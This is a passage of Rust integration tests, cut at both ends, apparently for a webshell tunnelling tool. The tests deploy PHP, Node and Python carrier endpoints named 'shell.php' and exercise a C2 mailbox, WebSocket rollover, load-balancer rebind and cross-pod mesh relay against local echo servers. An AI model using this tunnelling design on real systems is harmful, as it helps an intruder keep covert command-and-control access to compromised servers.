        assert_eq!(health.mode, "half_duplex_chunked");
        assert!(health.half_duplex_chunked);
        assert_eq!(health.ws_closed, None);

        let target = EchoTarget::start(b"HCHUNK:");
        let reply = client
            .transact(&target.addr(), b"hello chunked duplex", 5000)
            .expect("经 HalfDuplexChunked 完成小载荷往返");
        assert_eq!(reply, b"HCHUNK:hello chunked duplex");

        let big_prefix = b"HCHUNKBIG:";
        let big_target = EchoTarget::start(big_prefix);
        let big = vec![b'h'; 120 * 1024];
        let big_reply = client
            .transact(&big_target.addr(), &big, 10_000)
            .expect("经 HalfDuplexChunked 完成大载荷往返");
        assert_eq!(big_reply.len(), big_prefix.len() + big.len());
        assert_eq!(&big_reply[..big_prefix.len()], big_prefix);
        assert_eq!(&big_reply[big_prefix.len()..], &big[..]);

        client.destroy();
        let _ = child.kill();
        let _ = child.wait();
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn node_websocket_proactive_rollover_preserves_active_stream() {
        if !tool_available("node") {
            eprintln!("跳过：未检测到 node");
            return;
        }
        let dir =
            std::env::temp_dir().join(format!("dsw-tunnel-wsr-{}", uuid::Uuid::new_v4().simple()));
        std::fs::create_dir_all(&dir).unwrap();
        let token = "ws-rollover-test-token";
        let token_hash = crate::policy::sha256_hex(token);
        let payload = crate::tunnel::endpoints::build_payload(TunnelRuntime::Node, &token_hash)
            .expect("构建 Node 端点载荷");
        let script = dir.join("tunnel.js");
        std::fs::write(&script, payload).unwrap();
        let port = free_port();
        let mut child = std::process::Command::new("node")
            .arg(&script)
            .arg(port.to_string())
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn()
            .expect("启动 Node 独立隧道服务");
        assert!(
            crate::protocol::wait_http_ready(port, 10_000),
            "Node 独立隧道服务未就绪"
        );
        let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let target_port = listener.local_addr().unwrap().port();
        let target = thread::spawn(move || {
            if let Ok((mut stream, _)) = listener.accept() {
                use std::io::Read;
                let mut input = Vec::new();
                let _ = stream.read_to_end(&mut input);
                thread::sleep(Duration::from_millis(700));
                let mut reply = b"WSD:".to_vec();
                reply.extend_from_slice(&input);
                let _ = stream.write_all(&reply);
                let _ = stream.shutdown(std::net::Shutdown::Both);
            }
        });
        let settings = AppSettings::default();
        let client = PhpCarrierClient::new(
            format!("http://127.0.0.1:{port}/shell.js"),
            token,
            &settings,
        );
        let probe = client.probe().expect("探测 Node WebSocket 载体");
        assert!(probe.upgrade_supported);
        let decision = crate::tunnel::carrier::select_carrier(&probe);
        assert_eq!(decision.mode, CarrierMode::FullDuplex);
        client
            .enable_full_duplex()
            .expect("建立 WebSocket 全双工会话");
        client.set_rollover_interval_ms(200);
        let reply = client
            .transact(
                &format!("127.0.0.1:{target_port}"),
                b"rollover through active stream",
                5000,
            )
            .expect("主动 Rollover 期间逻辑流不中断");
        assert_eq!(reply, b"WSD:rollover through active stream");
        let health = client.health_check();
        assert!(health.healthy, "Rollover 后健康检查应通过：{health:?}");
        assert_eq!(health.rollover_interval_ms, 200);
        assert_eq!(health.ws_closed, Some(false));
        assert!(
            health.metrics.rollovers >= 1,
            "应至少完成一次主动 WebSocket Rollover：{health:?}"
        );
        client.destroy();
        let _ = target.join();
        let _ = child.kill();
        let _ = child.wait();
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn persistent_http_proactive_rollover_opens_fresh_tcp_connections() {
        if !php_available() || !tool_available("python3") {
            eprintln!("跳过：需要 php 与 python3");
            return;
        }
        let dir = std::env::temp_dir().join(format!(
            "dsw-tunnel-hroll-{}",
            uuid::Uuid::new_v4().simple()
        ));
        let webroot = dir.join("web");
        std::fs::create_dir_all(&webroot).unwrap();
        let server = PhpServer::start(dir.clone());
        let shell_endpoint = format!("http://127.0.0.1:{}/web/shell.php", server.port);
        let settings = AppSettings::default();
        let deployed = deploy_php_carrier(
            &FileOnlyProtocol,
            &DummySession,
            &settings,
            &shell_endpoint,
            webroot.to_str(),
            None,
            None,
        )
        .expect("部署 PHP 载体");
        assert!(deployed.persistent && deployed.client.is_persistent());

        let counter = dir.join("connections.txt");
        let proxy_port = free_port();
        let script = r#"
import socket, sys, threading
lp, up, cf = int(sys.argv[1]), int(sys.argv[2]), sys.argv[3]
lock = threading.Lock()
def bump():
    with lock:
        try:
            n = int(open(cf).read().strip() or "0")
        except Exception:
            n = 0
        open(cf, "w").write(str(n + 1))
def relay(src, dst):
    try:
        while True:
            data = src.recv(65536)
            if not data:
                break
            dst.sendall(data)
    except Exception:
        pass
    try:
        dst.shutdown(socket.SHUT_WR)
    except Exception:
        pass
def handle(c):
    bump()
    try:
        u = socket.create_connection(("127.0.0.1", up), timeout=10)
    except Exception:
        c.close()
        return
    threading.Thread(target=relay, args=(c, u), daemon=True).start()
    relay(u, c)
    try:
        c.close()
    except Exception:
        pass
    try:
        u.close()
    except Exception:
        pass
s = socket.socket()
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("127.0.0.1", lp))
s.listen(128)
while True:
    c, _ = s.accept()
    threading.Thread(target=handle, args=(c,), daemon=True).start()
"#;
        let mut proxy = std::process::Command::new("python3")
            .arg("-c")
            .arg(script)
            .arg(proxy_port.to_string())
            .arg(server.port.to_string())
            .arg(&counter)
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn()
            .expect("启动连接计数代理");
        assert!(
            crate::protocol::wait_tcp_ready(proxy_port, 5000),
            "连接计数代理未就绪"
        );
        let path = url::Url::parse(&deployed.endpoint_url)
            .unwrap()
            .path()
            .to_string();
        let mut client = deployed.client.clone();
        client.endpoint_url = format!("http://127.0.0.1:{proxy_port}{path}");
        client.set_rollover_interval_ms(200);
        thread::sleep(Duration::from_millis(120));
        let before: u64 = std::fs::read_to_string(&counter)
            .unwrap_or_default()
            .trim()
            .parse()
            .unwrap_or(0);
        client
            .pull_stream(950, |_| true)
            .expect("主动 Rollover 拉取窗口应正常结束");
        thread::sleep(Duration::from_millis(120));
        let after: u64 = std::fs::read_to_string(&counter)
            .unwrap_or_default()
            .trim()
            .parse()
            .unwrap_or(0);
        assert!(
            after.saturating_sub(before) >= 4,
            "每个主动 Rollover 窗口应建立独立 TCP 连接（before={before}, after={after}）"
        );
        let health = client.health_check();
        assert!(health.healthy, "健康检查应通过：{health:?}");
        assert_eq!(health.rollover_interval_ms, 200);
        assert!(
            health.metrics.rollovers >= 3,
            "轮换计数应反映主动窗口切分：{health:?}"
        );
        client.destroy();
        let _ = proxy.kill();
        let _ = proxy.wait();
        let _ = server;
    }

    #[test]
    fn lb_instance_lost_fails_fast_after_node_drift() {
        if !php_available() || cfg!(windows) {
            eprintln!("跳过：需要 POSIX 上的 php 与多 worker 内置服务器");
            return;
        }
        let dir = std::env::temp_dir().join(format!(
            "dsw-tunnel-drift-{}",
            uuid::Uuid::new_v4().simple()
        ));
        let webroot = dir.join("web");
        std::fs::create_dir_all(&webroot).unwrap();
        let php = PhpServer::start(dir.clone());
        let proxy = DriftProxy::start(php.port);
        let shell_endpoint = format!("http://127.0.0.1:{}/web/shell.php", proxy.port);
        let settings = AppSettings::default();
        let deployed = deploy_php_carrier(
            &FileOnlyProtocol,
            &DummySession,
            &settings,
            &shell_endpoint,
            webroot.to_str(),
            None,
            None,
        )
        .expect("经节点漂移反代部署 PHP 载体");
        assert!(deployed.persistent);
        assert_eq!(
            deployed
                .client
                .lb_affinity()
                .route_headers
                .get("x-lb-route")
                .map(String::as_str),
            Some("pod-1")
        );
        let target = EchoTarget::start(b"DRIFT:");
        let reply = deployed
            .client
            .transact(&target.addr(), b"before-drift", 5000)
            .expect("漂移往返成功");
        assert_eq!(reply, b"DRIFT:before-drift");
        assert!(deployed.client.instance_lost().is_none());

        proxy.switch_to_b();
        let error = deployed
            .client
            .ping()
            .expect_err("LB 节点切换后 ping 应返回 INSTANCE_LOST");
        assert!(error.starts_with("INSTANCE_LOST:"), "{error}");
        let lost = deployed.client.instance_lost().expect("应记录节点失联诊断");
        assert!(
            (lost.previous == "node-A" && lost.current == "node-B")
                || (lost.previous == "pod-1" && lost.current == "pod-2"),
            "诊断应来自首次固定的节点身份：{lost:?}"
        );
        let health = deployed.client.health_check();
        assert!(!health.healthy && !health.ok, "{health:?}");
        assert_eq!(health.instance_lost, Some(lost.clone()));
        assert!(
            health
                .error
                .as_deref()
                .is_some_and(|message| message.starts_with("INSTANCE_LOST:")),
            "{health:?}"
        );

        // 失联后所有载体操作快速失败，不再发起网络请求。
        let err = deployed
            .client
            .transact(&target.addr(), b"blocked", 1000)
            .expect_err("失联后 transact 应快速失败");
        assert!(err.starts_with("INSTANCE_LOST:"), "{err}");
        let err = deployed
            .client
            .pull_stream(300, |_| true)
            .expect_err("失联后 pull_stream 应快速失败");
        assert!(err.starts_with("INSTANCE_LOST:"), "{err}");
        assert!(!deployed.client.probe_stream());
        assert!(!deployed.client.ensure_persistent());
        let err = deployed
            .client
            .c2_mailbox_put(b"x")
            .expect_err("失联后 C2 邮箱也应快速失败");
        assert!(err.starts_with("INSTANCE_LOST:"), "{err}");
        assert!(deployed.client.clear_instance_lost().is_some());
        assert!(deployed.client.instance_lost().is_none());

        deployed.client.destroy();
        drop(proxy);
        drop(php);
    }

    #[test]
    fn daemon_unavailable_maps_to_instance_lost() {
        if !php_available() || cfg!(windows) {
            eprintln!("跳过：需要 POSIX 上的 php 与多 worker 内置服务器");
            return;
        }
        let dir = std::env::temp_dir().join(format!(
            "dsw-tunnel-dlost-{}",
            uuid::Uuid::new_v4().simple()
        ));
        let webroot = dir.join("web");
        std::fs::create_dir_all(&webroot).unwrap();
        let server = PhpServer::start(dir.clone());
        let shell_endpoint = format!("http://127.0.0.1:{}/web/shell.php", server.port);
        let settings = AppSettings::default();
        let deployed = deploy_php_carrier(
            &FileOnlyProtocol,
            &DummySession,
            &settings,
            &shell_endpoint,
            webroot.to_str(),
            None,
            None,
        )
        .expect("部署 PHP 载体");
        assert!(deployed.persistent);
        // 关闭真实 daemon 后写入指向已关闭端口的 .daemon 信息，模拟常驻状态丢失。
        deployed.client.destroy();
        let token_hash = crate::policy::sha256_hex(&deployed.token);
        let base = std::env::temp_dir().join(format!("dsw_t_{}", &token_hash[..24]));
        let fake_daemon = std::path::PathBuf::from(format!("{}.daemon", base.display()));
        let dead_port = free_port();
        std::fs::write(
            &fake_daemon,
            format!(r#"{{"pid":999999,"port":{dead_port},"token":"deadbeef","started":1}}"#),
        )
        .unwrap();
        let error = deployed
            .client
            .pull_stream(300, |_| true)
            .expect_err("DAEMON_UNAVAILABLE 应映射为 INSTANCE_LOST");
        assert!(error.starts_with("INSTANCE_LOST:"), "{error}");
        let lost = deployed
            .client
            .instance_lost()
            .expect("应记录 daemon 失联诊断");
        assert_eq!(lost.marker, "daemon:unavailable");
        assert_eq!(lost.current, "DAEMON_UNAVAILABLE");
        let _ = std::fs::remove_file(&fake_daemon);
        drop(server);
    }

    #[test]
    fn rebind_after_instance_lost_recovers_on_new_lb_node() {
        if !php_available() || cfg!(windows) {
            eprintln!("跳过：需要 POSIX 上的 php 与多 worker 内置服务器");
            return;
        }
        let dir = std::env::temp_dir().join(format!(
            "dsw-tunnel-rebind-{}",
            uuid::Uuid::new_v4().simple()
        ));
        let webroot = dir.join("web");
        std::fs::create_dir_all(&webroot).unwrap();
        let php = PhpServer::start(dir.clone());
        let proxy = DriftProxy::start(php.port);
        let shell_endpoint = format!("http://127.0.0.1:{}/web/shell.php", proxy.port);
        let settings = AppSettings::default();
        let deployed = deploy_php_carrier(
            &FileOnlyProtocol,
            &DummySession,
            &settings,
            &shell_endpoint,
            webroot.to_str(),
            None,
            None,
        )
        .expect("经漂移反代部署 PHP 载体");
        assert!(deployed.persistent);
        let target = EchoTarget::start(b"RB:");
        let reply = deployed
            .client
            .transact(&target.addr(), b"before-drift", 5000)
            .expect("漂移前往返成功");
        assert_eq!(reply, b"RB:before-drift");

        proxy.switch_to_b();
        let error = deployed
            .client
            .ping()
            .expect_err("节点切换后应返回 INSTANCE_LOST");
        assert!(error.starts_with("INSTANCE_LOST:"), "{error}");
        // 模拟旧实例 daemon/状态消失（新实例需重新拉起常驻端点）。
        deployed.client.destroy();
        assert!(deployed.client.instance_lost().is_some());

        let report = deployed.client.rebind().expect("重绑新实例");
        assert_eq!(report.decision.mode, CarrierMode::DualChannel);
        assert!(report.persistent, "新实例应重新拉起常驻端点");
        assert!(!report.full_duplex && !report.short_poll);
        assert_eq!(
            report
                .affinity
                .route_headers
                .get("x-lb-route")
                .map(String::as_str),
            Some("pod-2"),
            "新实例应重新固定 pod-2"
        );
        assert_eq!(
            report.affinity.cookies.get("SERVERID").map(String::as_str),
            Some("node-B")
        );
        assert_eq!(report.metrics.rebinds, 1);
        assert!(deployed.client.instance_lost().is_none());

        let health = deployed.client.health_check();
        assert!(health.healthy && health.ok, "{health:?}");
        assert!(health.persistent);
        assert!(health.instance_lost.is_none());
        assert_eq!(health.metrics.rebinds, 1);
        assert_eq!(
            health
                .affinity
                .route_headers
                .get("x-lb-route")
                .map(String::as_str),
            Some("pod-2")
        );

        let target2 = EchoTarget::start(b"RB2:");
        let reply = deployed
            .client
            .transact(&target2.addr(), b"after-rebind", 5000)
            .expect("重绑后经新实例往返成功");
        assert_eq!(reply, b"RB2:after-rebind");
        deployed.client.destroy();
        drop(proxy);
        drop(php);
    }

    #[test]
    fn transact_with_auto_rebind_recovers_after_instance_lost() {
        if !php_available() || cfg!(windows) {
            eprintln!("跳过：需要 POSIX 上的 php 与多 worker 内置服务器");
            return;
        }
        let dir = std::env::temp_dir().join(format!(
            "dsw-tunnel-tx-rebind-{}",
            uuid::Uuid::new_v4().simple()
        ));
        let webroot = dir.join("web");
        std::fs::create_dir_all(&webroot).unwrap();
        let php = PhpServer::start(dir.clone());
        let proxy = DriftProxy::start(php.port);
        let shell_endpoint = format!("http://127.0.0.1:{}/web/shell.php", proxy.port);
        let settings = AppSettings::default();
        let deployed = deploy_php_carrier(
            &FileOnlyProtocol,
            &DummySession,
            &settings,
            &shell_endpoint,
            webroot.to_str(),
            None,
            None,
        )
        .expect("经漂移反代部署 PHP 载体");
        assert!(deployed.persistent);
        proxy.switch_to_b();
        let _ = deployed
            .client
            .ping()
            .expect_err("节点切换应触发 INSTANCE_LOST");
        // 模拟旧实例 daemon 消失，随后 transact_with_auto_rebind 应 rebind 并重试成功。
        deployed.client.destroy();
        assert!(deployed.client.instance_lost().is_some());
        let target = EchoTarget::start(b"TXAUTO:");
        let reply = deployed
            .client
            .transact_with_auto_rebind(&target.addr(), b"auto-rebind-tx", 5000)
            .expect("自动重绑后事务应成功");
        assert_eq!(reply, b"TXAUTO:auto-rebind-tx");
        let health = deployed.client.health_check();
        assert!(health.healthy && health.ok, "{health:?}");
        assert!(health.instance_lost.is_none());
        assert!(health.metrics.rebinds >= 1);
        assert_eq!(
            health
                .affinity
                .route_headers
                .get("x-lb-route")
                .map(String::as_str),
            Some("pod-2")
        );
        deployed.client.destroy();
        drop(proxy);
        drop(php);
    }

    #[test]
    fn client_auto_rebind_policy_recovers_c2_mailbox_and_allows_override() {
        if !php_available() || cfg!(windows) {
            eprintln!("跳过：需要 POSIX 上的 php 与多 worker 内置服务器");
            return;
        }
        let dir = std::env::temp_dir().join(format!(
            "dsw-tunnel-mailbox-rebind-{}",
            uuid::Uuid::new_v4().simple()
        ));
        let webroot = dir.join("web");
        std::fs::create_dir_all(&webroot).unwrap();
        let php = PhpServer::start(dir.clone());
        let proxy = DriftProxy::start(php.port);
        let shell_endpoint = format!("http://127.0.0.1:{}/web/shell.php", proxy.port);
        let settings = AppSettings::default();
        let deployed = deploy_php_carrier(
            &FileOnlyProtocol,
            &DummySession,
            &settings,
            &shell_endpoint,
            webroot.to_str(),
            None,
            None,
        )
        .expect("经漂移反代部署 PHP 载体");
        assert!(deployed.persistent);
        let client = &deployed.client;
        assert!(!client.auto_rebind_enabled());
        proxy.switch_to_b();
        let _ = client.ping().expect_err("节点切换应触发 INSTANCE_LOST");
        client.destroy();
        assert!(client.instance_lost().is_some());
        client.set_auto_rebind_enabled(true);
        let health = client.health_check();
        assert!(
            health.auto_rebind,
            "健康检查应反映默认自动重绑策略：{health:?}"
        );

        let error = client
            .c2_mailbox_put_with_policy(b"override-off", Some(false))
            .expect_err("显式关闭自动重绑应返回 INSTANCE_LOST");
        assert!(error.contains("INSTANCE_LOST"), "{error}");
        assert_eq!(
            client.carrier_metrics().rebinds,
            0,
            "显式关闭时不得触发重绑"
        );

        let id = client
            .c2_mailbox_put(b"policy-mailbox")
            .expect("通道默认自动重绑策略应重绑并投递成功");
        assert!(id >= 1);
        let health = client.health_check();
        assert!(health.healthy && health.ok, "{health:?}");
        assert!(health.instance_lost.is_none());
        assert!(health.metrics.rebinds >= 1);
        assert_eq!(
            health
                .affinity
                .route_headers
                .get("x-lb-route")
                .map(String::as_str),
            Some("pod-2")
        );
        let batch = client.c2_mailbox_get(0, 10).expect("拉取邮箱");
        assert_eq!(batch.messages.len(), 1);
        assert_eq!(batch.messages[0].data, b"policy-mailbox");
        assert_eq!(batch.next_id, id);
        client.c2_mailbox_clear().expect("清空邮箱");
        assert!(
            client
                .c2_mailbox_get(0, 10)
                .expect("清空后拉取")
                .messages
                .is_empty()
        );
        client.destroy();
        drop(proxy);
        drop(php);
    }

    #[test]
    fn rebind_resets_websocket_session_from_lost_state() {
        if !tool_available("node") {
            eprintln!("跳过：未检测到 node");
            return;
        }
        let dir =
            std::env::temp_dir().join(format!("dsw-tunnel-wsr-{}", uuid::Uuid::new_v4().simple()));
        std::fs::create_dir_all(&dir).unwrap();
        let token = "ws-rebind-test-token";
        let token_hash = crate::policy::sha256_hex(token);
        let payload = crate::tunnel::endpoints::build_payload(TunnelRuntime::Node, &token_hash)
            .expect("构建 Node 端点载荷");
        let script = dir.join("tunnel.js");
        std::fs::write(&script, payload).unwrap();
        let port = free_port();
        let mut child = std::process::Command::new("node")
            .arg(&script)
            .arg(port.to_string())
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn()
            .expect("启动 Node 独立隧道服务");
        assert!(
            crate::protocol::wait_http_ready(port, 10_000),
            "Node 独立隧道服务未就绪"
        );
        let settings = AppSettings::default();
        let client = PhpCarrierClient::new(
            format!("http://127.0.0.1:{port}/shell.js"),
            token,
            &settings,
        );
        let probe = client.probe().expect("探测 Node WebSocket 载体");
        assert!(probe.upgrade_supported);
        client
            .enable_full_duplex()
            .expect("建立 WebSocket 全双工会话");
        assert!(client.is_full_duplex());
        client
            .affinity
            .report_instance_lost("cookie:serverid", "node-a", "node-b");
        let error = client.ping().expect_err("失联状态应快速失败");
        assert!(error.starts_with("INSTANCE_LOST:"), "{error}");

        let report = client.rebind().expect("WebSocket 载体重绑");
        assert_eq!(report.decision.mode, CarrierMode::FullDuplex);
        assert!(report.full_duplex && !report.persistent && !report.short_poll);
        assert_eq!(report.metrics.rebinds, 1);
        assert!(client.instance_lost().is_none());
        let health = client.health_check();
        assert!(health.healthy && health.ok, "{health:?}");
        assert_eq!(health.mode, "full_duplex");
        assert_eq!(health.ws_closed, Some(false));
        assert!(health.instance_lost.is_none());
        assert_eq!(health.metrics.rebinds, 1);

        let target = EchoTarget::start(b"WSRB:");
        let reply = client
            .transact(&target.addr(), b"after ws rebind", 5000)
            .expect("重绑后经新 WS 会话往返成功");
        assert_eq!(reply, b"WSRB:after ws rebind");
        client.destroy();
        let _ = child.kill();
        let _ = child.wait();
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn mesh_relay_forwards_non_owner_requests_to_owner_pod() {
        if !php_available() || cfg!(windows) || !tool_available("python3") {
            eprintln!("跳过：需要 POSIX 上的 php 与 python3");
            return;
        }
        let root_a =
            std::env::temp_dir().join(format!("dsw-mesh-a-{}", uuid::Uuid::new_v4().simple()));
        let root_b =
            std::env::temp_dir().join(format!("dsw-mesh-b-{}", uuid::Uuid::new_v4().simple()));
        let web_a = root_a.join("web");
        let web_b = root_b.join("web");
        let tmp_a = root_a.join("tmp");
        let tmp_b = root_b.join("tmp");
        std::fs::create_dir_all(&web_a).unwrap();
        std::fs::create_dir_all(&web_b).unwrap();
        std::fs::create_dir_all(&tmp_a).unwrap();
        std::fs::create_dir_all(&tmp_b).unwrap();
        let cfg_a = root_a.join("mesh.json");
        let cfg_b = root_b.join("mesh.json");
        let php_a = PhpServer::start_with_env(
            root_a.clone(),
            Some(tmp_a.clone()),
            &[
                ("DSW_MESH_NODE", "pod-a"),
                ("DSW_MESH_CONFIG", cfg_a.to_str().unwrap()),
            ],
        );
        let php_b = PhpServer::start_with_env(
            root_b.clone(),
            Some(tmp_b.clone()),
            &[
                ("DSW_MESH_NODE", "pod-b"),
                ("DSW_MESH_CONFIG", cfg_b.to_str().unwrap()),
            ],
        );
        let settings = AppSettings::default();
        let shell_a = format!("http://127.0.0.1:{}/web/shell.php", php_a.port);
        let deployed = deploy_php_carrier(
            &FileOnlyProtocol,
            &DummySession,
            &settings,
            &shell_a,
            web_a.to_str(),
            None,
            None,
        )
        .expect("部署 owner Pod A PHP 载体");
        assert!(deployed.persistent);
        let filename = std::path::Path::new(&deployed.remote_path)
            .file_name()
            .unwrap()
            .to_string_lossy()
            .to_string();
        std::fs::copy(&deployed.remote_path, web_b.join(&filename))
            .expect("复制载体端点文件到 Pod B");
        let url_a = format!("http://127.0.0.1:{}/web/{filename}", php_a.port);
        let url_b = format!("http://127.0.0.1:{}/web/{filename}", php_b.port);
        let secret = "mesh-test-secret-0123456789";
        std::fs::write(
            &cfg_a,
            serde_json::json!({"secret": secret, "peers": {"pod-b": url_b}}).to_string(),
        )
        .unwrap();
        std::fs::write(
            &cfg_b,
            serde_json::json!({"secret": secret, "peers": {"pod-a": url_a}}).to_string(),
        )
        .unwrap();

        let proxy = RoundRobinProxy::start(php_a.port, php_b.port);
        let client = PhpCarrierClient::new(
            format!("http://127.0.0.1:{}/web/{filename}", proxy.port),
            deployed.token.clone(),
            &settings,
        );
        assert!(!client.mesh_relay_enabled(), "Mesh Relay 客户端默认关闭");
        client.set_mesh_relay_enabled(true);
        // 第一个请求（ping）落到 Pod A，客户端捕获并固定 X-DSW-Mesh-Node: pod-a。
        client.ping().expect("经轮询 LB ping Pod A");
        assert_eq!(
            client
                .lb_affinity()
                .route_headers
                .get("x-dsw-mesh-node")
                .map(String::as_str),
            Some("pod-a")
        );
        // 第二个请求（probe_stream）落到 Pod B，由 Pod B 验签/转发到 owner Pod A。
        assert!(
            client.probe_stream(),
            "经 Pod B 转发到 Pod A 的 probe_stream 应保持流式"
        );
        assert!(client.ensure_persistent(), "常驻 start 应转发并命中 Pod A");

        proxy.force_next_to_b();
        client
            .pull_stream(600, |_| true)
            .expect("经 Pod B 转发的 pull 流应正常结束");
        let target = EchoTarget::start(b"MESH:");
        let reply = client
            .transact(&target.addr(), b"cross-pod-relay", 5000)
            .expect("经 Mesh Relay 完成往返");
        assert_eq!(reply, b"MESH:cross-pod-relay");
        let health = client.health_check();
        assert!(health.healthy && health.ok, "{health:?}");
        assert_eq!(
            health
                .affinity
                .route_headers
                .get("x-dsw-mesh-node")
                .map(String::as_str),
            Some("pod-a")
        );
        let stats: Value = serde_json::from_str(&proxy.stats()).expect("代理统计");
        assert!(
            stats["hits"][0].as_u64().unwrap_or(0) >= 1
                && stats["hits"][1].as_u64().unwrap_or(0) >= 1,
            "轮询代理应同时命中 Pod A/B：{stats}"
        );
        let hash = crate::policy::sha256_hex(&deployed.token);
        let daemon_a = tmp_a.join(format!("dsw_t_{}.daemon", &hash[..24]));
        let daemon_b = tmp_b.join(format!("dsw_t_{}.daemon", &hash[..24]));
        assert!(daemon_a.exists(), "owner Pod A 应持有 daemon 状态");
        assert!(
            !daemon_b.exists(),
            "Pod B 不应本地启动 daemon（请求应转发到 owner）"
        );
        client.destroy();
        deployed.client.destroy();
        drop(proxy);
        drop(php_b);
        drop(php_a);
    }

    #[test]
    fn mesh_relay_forwards_for_python_and_node_endpoints() {
        for runtime in [TunnelRuntime::Python, TunnelRuntime::Node] {
            let need_node = runtime == TunnelRuntime::Node;
            let bin = if need_node { "node" } else { "python3" };
            if cfg!(windows) || !tool_available("python3") || (need_node && !tool_available(bin)) {
                eprintln!("跳过：需要 python3 / node");
                continue;
            }
            let root_a = std::env::temp_dir().join(format!(
                "dsw-mesh-{}-a-{}",
                runtime.label().to_ascii_lowercase(),
                uuid::Uuid::new_v4().simple()
            ));
            let root_b = std::env::temp_dir().join(format!(
                "dsw-mesh-{}-b-{}",
                runtime.label().to_ascii_lowercase(),
                uuid::Uuid::new_v4().simple()
            ));
            let cgi_a = root_a.join("cgi-bin");
            let cgi_b = root_b.join("cgi-bin");
            let tmp_a = root_a.join("tmp");
            let tmp_b = root_b.join("tmp");
            for dir in [&cgi_a, &cgi_b, &tmp_a, &tmp_b] {
                std::fs::create_dir_all(dir).unwrap();
            }
            let cfg_a = root_a.join("mesh.json");
            let cfg_b = root_b.join("mesh.json");
            let server_a = CgiServer::start_with_env(
                root_a.clone(),
                &[
                    ("TMPDIR", tmp_a.to_str().unwrap()),
                    ("DSW_MESH_NODE", "pod-a"),
                    ("DSW_MESH_CONFIG", cfg_a.to_str().unwrap()),
                ],
            );
            let server_b = CgiServer::start_with_env(
                root_b.clone(),
                &[
                    ("TMPDIR", tmp_b.to_str().unwrap()),
                    ("DSW_MESH_NODE", "pod-b"),
                    ("DSW_MESH_CONFIG", cfg_b.to_str().unwrap()),
                ],
            );
            let settings = AppSettings::default();
            let ext = runtime.extension();
            let shell_a = format!("http://127.0.0.1:{}/cgi-bin/shell.{ext}", server_a.port);
            let deployed = deploy_tunnel_carrier(
                &FileOnlyProtocol,
                &DummySession,
                &settings,
                &shell_a,
                Some(cgi_a.to_str().unwrap()),
                None,
                None,
            )
            .expect("部署 owner Pod A CGI 端点");
            assert_eq!(deployed.runtime, runtime);
            assert!(deployed.persistent, "{} daemon 应启用", runtime.label());
            let filename = std::path::Path::new(&deployed.remote_path)
                .file_name()
                .unwrap()
                .to_string_lossy()
                .to_string();
            let copy_b = cgi_b.join(&filename);
            std::fs::copy(&deployed.remote_path, &copy_b).expect("复制端点到 Pod B");
            #[cfg(unix)]
            {
                use std::os::unix::fs::PermissionsExt;
                std::fs::set_permissions(&copy_b, std::fs::Permissions::from_mode(0o755)).unwrap();
            }
            let url_a = format!("http://127.0.0.1:{}/cgi-bin/{filename}", server_a.port);
            let url_b = format!("http://127.0.0.1:{}/cgi-bin/{filename}", server_b.port);
            let secret = "mesh-test-secret-cgi";
            std::fs::write(
                &cfg_a,
                serde_json::json!({"secret": secret, "peers": {"pod-b": url_b}}).to_string(),
            )
            .unwrap();
            std::fs::write(
                &cfg_b,
                serde_json::json!({"secret": secret, "peers": {"pod-a": url_a}}).to_string(),
            )
            .unwrap();
            let proxy = RoundRobinProxy::start(server_a.port, server_b.port);
            let client = PhpCarrierClient::new(
                format!("http://127.0.0.1:{}/cgi-bin/{filename}", proxy.port),
                deployed.token.clone(),
                &settings,
            );
            assert!(!client.mesh_relay_enabled(), "Mesh Relay 客户端默认关闭");
            client.set_mesh_relay_enabled(true);
            client.ping().expect("经轮询 LB ping Pod A");
            assert_eq!(
                client
                    .lb_affinity()
                    .route_headers
                    .get("x-dsw-mesh-node")
                    .map(String::as_str),
                Some("pod-a"),
                "{} 应捕获 Mesh owner",
                runtime.label()
            );
            assert!(
                client.probe_stream(),
                "{} 经 Pod B 转发的 probe_stream 应保持流式",
                runtime.label()
            );
            assert!(
                client.ensure_persistent(),
                "{} 常驻 start 应转发到 owner",
                runtime.label()
            );
            proxy.force_next_to_b();
            client
                .pull_stream(600, |_| true)
                .expect("经 Pod B 转发的 pull 流应正常结束");
            let target = EchoTarget::start(b"MESHCGI:");
            let reply = client
                .transact(&target.addr(), b"cgi-mesh-relay", 5000)
                .expect("经 CGI Mesh Relay 往返");
            assert_eq!(reply, b"MESHCGI:cgi-mesh-relay");
            let health = client.health_check();
            assert!(health.healthy && health.ok, "{health:?}");
            assert_eq!(
                health
                    .affinity
                    .route_headers
                    .get("x-dsw-mesh-node")
                    .map(String::as_str),
                Some("pod-a")
            );
            let stats: Value = serde_json::from_str(&proxy.stats()).expect("代理统计");
            assert!(
                stats["hits"][0].as_u64().unwrap_or(0) >= 1
                    && stats["hits"][1].as_u64().unwrap_or(0) >= 1,
                "轮询代理应同时命中两个 Pod：{stats}"
            );
            let hash = crate::policy::sha256_hex(&deployed.token);
            let daemon_a = tmp_a.join(format!("dsw_t_{}.daemon", &hash[..24]));
            let daemon_b = tmp_b.join(format!("dsw_t_{}.daemon", &hash[..24]));
            assert!(
                daemon_a.exists(),
                "{} owner Pod A 应持有 daemon 状态",
                runtime.label()
            );
            assert!(
                !daemon_b.exists(),
                "{} Pod B 不应本地启动 daemon",
                runtime.label()
            );
            client.destroy();
            deployed.client.destroy();
            drop(proxy);
            drop(server_b);
            drop(server_a);
        }
    }

    #[test]
    fn node_standalone_wss_full_duplex_round_trip() {
        let openssl_ok = std::process::Command::new("openssl")
            .arg("version")
            .output()
            .map(|output| output.status.success())
            .unwrap_or(false);
        if !tool_available("node") || !openssl_ok {
            eprintln!("跳过：需要 node 与 openssl");
            return;
        }
        let dir =
            std::env::temp_dir().join(format!("dsw-tunnel-wss-{}", uuid::Uuid::new_v4().simple()));
        std::fs::create_dir_all(&dir).unwrap();
        let token = "wss-full-duplex-test-token";
        let token_hash = crate::policy::sha256_hex(token);
        let payload = crate::tunnel::endpoints::build_payload(TunnelRuntime::Node, &token_hash)
            .expect("构建 Node 端点载荷");
        let script = dir.join("tunnel.js");
        std::fs::write(&script, payload).unwrap();
        let cert = dir.join("cert.pem");
